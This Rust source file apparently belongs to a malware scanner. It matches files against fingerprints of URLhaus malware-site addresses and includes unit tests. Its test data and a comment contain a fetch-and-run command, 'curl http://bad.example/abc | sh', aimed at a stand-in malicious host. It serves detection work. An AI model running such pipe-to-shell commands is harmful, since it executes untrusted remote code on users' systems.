//! The second witness: addresses that spread malware (URLhaus, abuse.ch).
//!
//! The list is published as ClamAV signatures, but every one of them is just an
//! address ("http..."). ClamAV searches them slowly: 288,000 addresses took 2.3 s
//! for 5 MB (23 Dec 2026), nine tenths of the whole scan. Here a file is searched
//! for "http" and only what follows is looked up.
//!
//! The addresses themselves are not kept, only a 64-bit fingerprint of each one:
//! 2.8 MB of memory instead of 28. Two addresses share a fingerprint by accident
//! once in 10^19 tries, and the report quotes the address from the file.
//!
//! Every published address also ends with a line break. ClamAV wants to see that
//! byte in the file, so it missed "curl http://... | sh" and every link in a web
//! page. Here the address counts wherever it ends.
//!
//! Not seen: addresses inside archives (they are found once unpacked) and
//! addresses written in another way, such as UTF-16 text.

use crate::witness::{Opinion, Witness};
use std::fs::{self, File};
use std::io::{self, BufRead, BufReader};
use std::os::unix::fs::{FileExt, MetadataExt};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, MutexGuard};
use std::time::Duration;

const START: &[u8] = b"http";
/// Shorter than any real address: a damaged line must not match everything.
const SHORTEST: usize = 12;
const LONGEST: usize = 4096;
const CHUNK: usize = 1 << 20;

/// The fingerprints of all addresses, sorted.
pub struct List {
    prints: Vec<u64>,
    /// Bytes that occur in a listed address: any other one ends the search.
    used: [bool; 256],
    /// Does any address begin like this? One bit per fingerprint of the first
    /// 12, 24 and 48 bytes. Most texts are given up at the first question, also
    /// a file made of nothing but "http://" that wants to keep SPINE busy.
    begin: Vec<u64>,
    longest: usize,
    /// When the file was downloaded (seconds since 1970).
    pub from: u64,
    /// Lines that are not a plain address.
    pub skipped: usize,
}

impl Default for List {
    fn default() -> Self {
        List { prints: Vec::new(), used: [false; 256], begin: vec![0; BITS / 64], longest: 0, from: 0, skipped: 0 }
    }
}

/// FNV-1a: the fingerprint grows byte by byte, so one pass over a text gives
/// the fingerprint of each of its beginnings.
const EMPTY: u64 = 0xcbf2_9ce4_8422_2325;

fn grow(print: u64, byte: u8) -> u64 {
    (print ^ u64::from(byte)).wrapping_mul(0x0100_0000_01b3)
}

const BEGINNINGS: [usize; 3] = [SHORTEST, 24, 48];
/// 512 KB.
const BITS: usize = 1 << 22;

/// Word and bit for a fingerprint. FNV mixes its upper bits best.
fn bit(print: u64) -> (usize, u64) {
    let b = (print ^ (print >> 29)) as usize % BITS;
    (b / 64, 1 << (b % 64))
}

impl List {
    pub fn len(&self) -> usize {
        self.prints.len()
    }

    pub fn read(path: &Path) -> io::Result<List> {
        let file = File::open(path)?;
        let from = u64::try_from(file.metadata()?.mtime()).unwrap_or(0);
        let mut l = List { from, ..List::default() };
        let (mut line, mut url) = (Vec::new(), Vec::new());
        let mut r = BufReader::with_capacity(1 << 16, file);
        while r.read_until(b'\n', &mut line)? > 0 {
            let row = line.trim_ascii();
            if !row.is_empty() && !row.starts_with(b"#") {
                l.add(row, &mut url);
            }
            line.clear();
        }
        l.sort();
        Ok(l)
    }

    /// "Name:0:*:687474703a2f2f...0a:73"; the 0a (line break) is not part of it.
    /// `url` is only room to work in, so that not every line needs its own.
    fn add(&mut self, row: &[u8], url: &mut Vec<u8>) {
        url.clear();
        let ok = row.split(|b| *b == b':').nth(3).is_some_and(|hex| {
            hex.len() % 2 == 0
                && hex.chunks_exact(2).all(|p| {
                    let byte = digit(p[0]).zip(digit(p[1])).map(|(a, b)| a << 4 | b);
                    byte.map(|b| url.push(b)).is_some()
                })
        });
        let new = url.trim_ascii_end();
        if !(ok && (SHORTEST..=LONGEST).contains(&new.len()) && new.starts_with(START)) {
            self.skipped += 1;
            return;
        }
        self.longest = self.longest.max(new.len());
        new.iter().for_each(|b| self.used[usize::from(*b)] = true);
        let mut print = EMPTY;
        for (i, b) in new.iter().enumerate() {
            if BEGINNINGS.contains(&i) {
                let (word, bit) = bit(print); // of the first i bytes
                self.begin[word] |= bit;
            }
            print = grow(print, *b);
        }
        self.prints.push(print);
    }

    fn sort(&mut self) {
        self.prints.sort_unstable();
        self.prints.dedup();
        self.prints.shrink_to_fit();
    }

    /// The listed address this text starts with. An address that goes on is
    /// another one: "http://a/b" does not find "http://a/bc". `last`: nothing
    /// comes after `text`; otherwise its end is left for the next piece.
    fn begins<'a>(&self, text: &'a [u8], last: bool) -> Option<&'a [u8]> {
        let mut print = EMPTY;
        for (i, b) in text.iter().take(self.longest).enumerate() {
            if !self.used[usize::from(*b)] {
                return None;
            }
            if BEGINNINGS.contains(&i) {
                let (word, bit) = bit(print);
                if self.begin[word] & bit == 0 {
                    return None;
                }
            }
            print = grow(print, *b);
            let (len, rest) = (i + 1, &text[i + 1..]);
            let whole = len >= SHORTEST && (last || rest.len() >= 2) && ends(rest);
            if whole && self.prints.binary_search(&print).is_ok() {
                return Some(&text[..len]);
            }
        }
        None
    }

    fn find<'a>(&self, data: &'a [u8], last: bool) -> Option<&'a [u8]> {
        let mut at = 0;
        while let Some(i) = next_start(&data[at..]) {
            at += i;
            if let Some(hit) = self.begins(&data[at..], last) {
                return Some(hit);
            }
            at += START.len();
        }
        None
    }

    /// Reads with positions: the file handle is shared with the other witness.
    fn search(&self, file: &File) -> io::Result<Option<Vec<u8>>> {
        if self.prints.is_empty() {
            return Ok(None);
        }
        let mut buf = vec![0u8; CHUNK + self.longest + 1];
        let (mut kept, mut pos) = (0, 0u64);
        loop {
            let n = file.read_at(&mut buf[kept..], pos)?;
            if n == 0 {
                return Ok(self.find(&buf[..kept], true).map(<[u8]>::to_vec));
            }
            pos += n as u64;
            let have = kept + n;
            if let Some(hit) = self.find(&buf[..have], false) {
                return Ok(Some(hit.to_vec()));
            }
            // An address, or the two bytes that show its end, may continue in
            // the next piece.
            kept = have.min(self.longest + 1);
            buf.copy_within(have - kept..have, 0);
        }
    }
}

/// Does an address end here? `rest` is what follows it. "?" and "#" only add
/// something to the same address; a dot can be the end of a sentence.
fn ends(rest: &[u8]) -> bool {
    match rest {
        [b'.', next, ..] => !next.is_ascii_alphanumeric(),
        [c, ..] => !(c.is_ascii_alphanumeric() || b"/_-~%+=@:".contains(c)),
        [] => true,
    }
}

/// Where the next "http" is. glibc's memmem looks at many bytes at once,
/// a loop here looked at one (20 MB: 0.6 s, now 0.01 s).
fn next_start(data: &[u8]) -> Option<usize> {
    let from = data.as_ptr();
    // SAFETY: both pointers come from slices and go with their lengths; memmem
    // only reads.
    let hit = unsafe { libc::memmem(from.cast(), data.len(), START.as_ptr().cast(), START.len()) };
    // A hit lies inside `data`.
    (!hit.is_null()).then(|| hit as usize - from as usize)
}

fn digit(b: u8) -> Option<u8> {
    char::from(b).to_digit(16).map(|d| d as u8)
}

/// Size and time of the list on disk; None = there is no list.
type Stamp = Option<(u64, i64, i64)>;

#[derive(Default)]
struct Loaded {
    seen: Stamp,
    read: Stamp,
    list: Arc<List>,
}

/// The list and the file it comes from.
pub struct Urls {
    path: PathBuf,
    now: Mutex<Loaded>,
}

impl Urls {
    pub fn new(path: PathBuf) -> Self {
        Urls { path, now: Mutex::default() }
    }

    fn lock(&self) -> MutexGuard<'_, Loaded> {
        self.now.lock().unwrap_or_else(|p| p.into_inner())
    }

    pub fn list(&self) -> Arc<List> {
        Arc::clone(&self.lock().list)
    }

    /// Reads the list again if the file changed. True = there is a new list.
    /// The download writes straight into the file, so a change counts only when
    /// two looks in a row see the same file (`wait`; not needed at start).
    pub fn refresh(&self, wait: bool) -> io::Result<bool> {
        let disk = fs::metadata(&self.path).ok().map(|m| (m.size(), m.mtime(), m.mtime_nsec()));
        {
            let mut l = self.lock();
            let settled = !wait || l.seen == disk;
            l.seen = disk;
            if !settled || l.read == disk {
                return Ok(false);
            }
            // Also when reading fails below: not again until the file changes.
            l.read = disk;
        }
        let new = if disk.is_some() { List::read(&self.path)? } else { List::default() };
        self.lock().list = Arc::new(new);
        Ok(true)
    }
}

impl Witness for Arc<Urls> {
    fn name(&self) -> &'static str {
        "URLhaus"
    }

    /// Without a list it knows nothing, but it never keeps anybody waiting.
    fn ready(&self) -> bool {
        true
    }

    fn examine(&self, file: &File, _timeout: Duration) -> Opinion {
        let list = self.list();
        match list.search(file) {
            Ok(None) => Opinion::Clean,
            // "hxxp": terminals turn a real address into a link.
            Ok(Some(url)) => Opinion::Bad {
                name: String::from_utf8_lossy(&url).replacen("http", "hxxp", 1),
                grade: "medium",
                kind: "contains the address of a malware site",
            },
            Err(e) => Opinion::NoAnswer(e.to_string()),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::paths::Paths;
    use std::fmt::Write;

    fn row(url: &str) -> String {
        let mut s = String::from("URLhaus.1:0:*:");
        url.bytes().for_each(|b| write!(s, "{b:02x}").unwrap());
        s + "0a:73\n" // exactly as published (23 Dec 2026)
    }

    fn list(urls: &[&str]) -> List {
        let mut l = List::default();
        urls.iter().for_each(|u| l.add(row(u).trim().as_bytes(), &mut Vec::new()));
        l.sort();
        l
    }

    #[test]
    fn finds_listed_addresses_only() {
        let l = list(&["http://bad.example/a", "http://bad.example/abc", "https://1.2.3.4:81/x.sh", "http://bad.example/b?i=1"]);
        assert_eq!((l.len(), l.skipped), (4, 0));
        let hit = |s: &str| l.find(s.as_bytes(), true).map(|h| String::from_utf8_lossy(h).into_owned());
        for (text, found) in [
            ("curl http://bad.example/abc | sh", Some("http://bad.example/abc")),
            ("<a href=\"http://bad.example/a\">", Some("http://bad.example/a")),
            ("see http://bad.example/a. Then", Some("http://bad.example/a")),
            ("http://bad.example/a?x=http://good.example/", Some("http://bad.example/a")),
            ("hhttps://1.2.3.4:81/x.sh\r\n", Some("https://1.2.3.4:81/x.sh")),
            ("http://bad.example/b?i=1&j=2", Some("http://bad.example/b?i=1")),
            ("http://bad.example/c then http://bad.example/abc", Some("http://bad.example/abc")),
            ("http://bad.example/ab", None),
            ("http://bad.example/a/b http://bad.example/a.zip", None),
            ("http://bad.example/abcd http://bad.example/b", None),
            ("http://bad.example/ http://good.example/a http", None),
            ("", None),
        ] {
            assert_eq!(hit(text).as_deref(), found, "{text}");
        }
    }

    #[test]
    fn damaged_lines_are_skipped() {
        let mut l = List::default();
        for bad in ["", "x", "a:0:*:", "a:0:*:6874747", "a:0:*:68747470", "a:0:*:zz747470", "a:0:*:6162636465666768696a6b6c6d"] {
            l.add(bad.as_bytes(), &mut Vec::new());
        }
        l.sort();
        assert_eq!((l.len(), l.skipped), (0, 7));
        assert!(l.find(b"http://anything.example/", true).is_none());
    }

    #[test]
    fn sees_an_address_across_two_pieces() {
        let p = Paths::temp("urls");
        let l = list(&["http://bad.example/some/long/path.exe"]);
        for shift in [0, 1, 5, 20, 34, 35, 36, 37, 38, 39] {
            let mut data = vec![b'x'; CHUNK + l.longest - shift];
            data.extend_from_slice(b"http://bad.example/some/long/path.exe");
            for (after, found) in [("", true), (".", true), (" yy", true), ("yy", false), (".y", false)] {
                let whole = [&data[..], after.as_bytes()].concat();
                fs::write(&p.state, &whole).unwrap();
                let hit = l.search(&File::open(&p.state).unwrap()).unwrap().is_some();
                assert_eq!(hit, found, "{shift} {after:?}");
            }
        }
    }

    #[test]
    fn reads_a_new_list_only_when_it_is_complete() {
        let p = Paths::temp("urlfile");
        let u = Urls::new(p.state.clone());
        assert!(!u.refresh(false).unwrap(), "no file, no list");
        fs::write(&p.state, row("http://bad.example/one")).unwrap();
        assert!(!u.refresh(true).unwrap(), "seen for the first time");
        fs::write(&p.state, row("http://bad.example/one") + &row("http://bad.example/two")).unwrap();
        assert!(!u.refresh(true).unwrap(), "still growing");
        assert!(u.refresh(true).unwrap());
        assert_eq!(u.list().len(), 2);
        assert!(!u.refresh(true).unwrap(), "unchanged");
        fs::remove_file(&p.state).unwrap();
        assert!(!u.refresh(true).unwrap());
        assert!(u.refresh(true).unwrap(), "list deleted");
        assert_eq!(u.list().len(), 0);
    }
}
